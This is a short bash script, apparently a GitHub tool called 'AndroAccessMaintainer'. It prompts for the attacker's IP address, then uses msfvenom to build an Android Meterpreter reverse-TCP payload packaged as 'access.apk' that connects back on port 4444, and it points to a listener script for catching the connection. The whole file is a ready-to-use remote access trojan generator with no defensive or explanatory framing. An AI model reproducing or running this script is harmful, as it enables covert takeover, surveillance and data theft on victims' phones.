#!/bin/bash

clear
echo "============================"
echo "   🔒 AndroAccessMaintainer"
echo "   Created by evertrustai"
echo "   GitHub: github.com/evertrustai"
echo "============================"
echo ""

read -p "Enter LHOST (Your IP): " LHOST
LPORT="4444"
APK_NAME="access.apk"
OUTPUT_DIR="output"

mkdir -p $OUTPUT_DIR

echo "[+] Generating APK..."
msfvenom -p android/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -o $OUTPUT_DIR/$APK_NAME

echo "[+] APK saved in $OUTPUT_DIR/$APK_NAME"
echo "[*] Run ./start_listener.sh to listen for the connection"
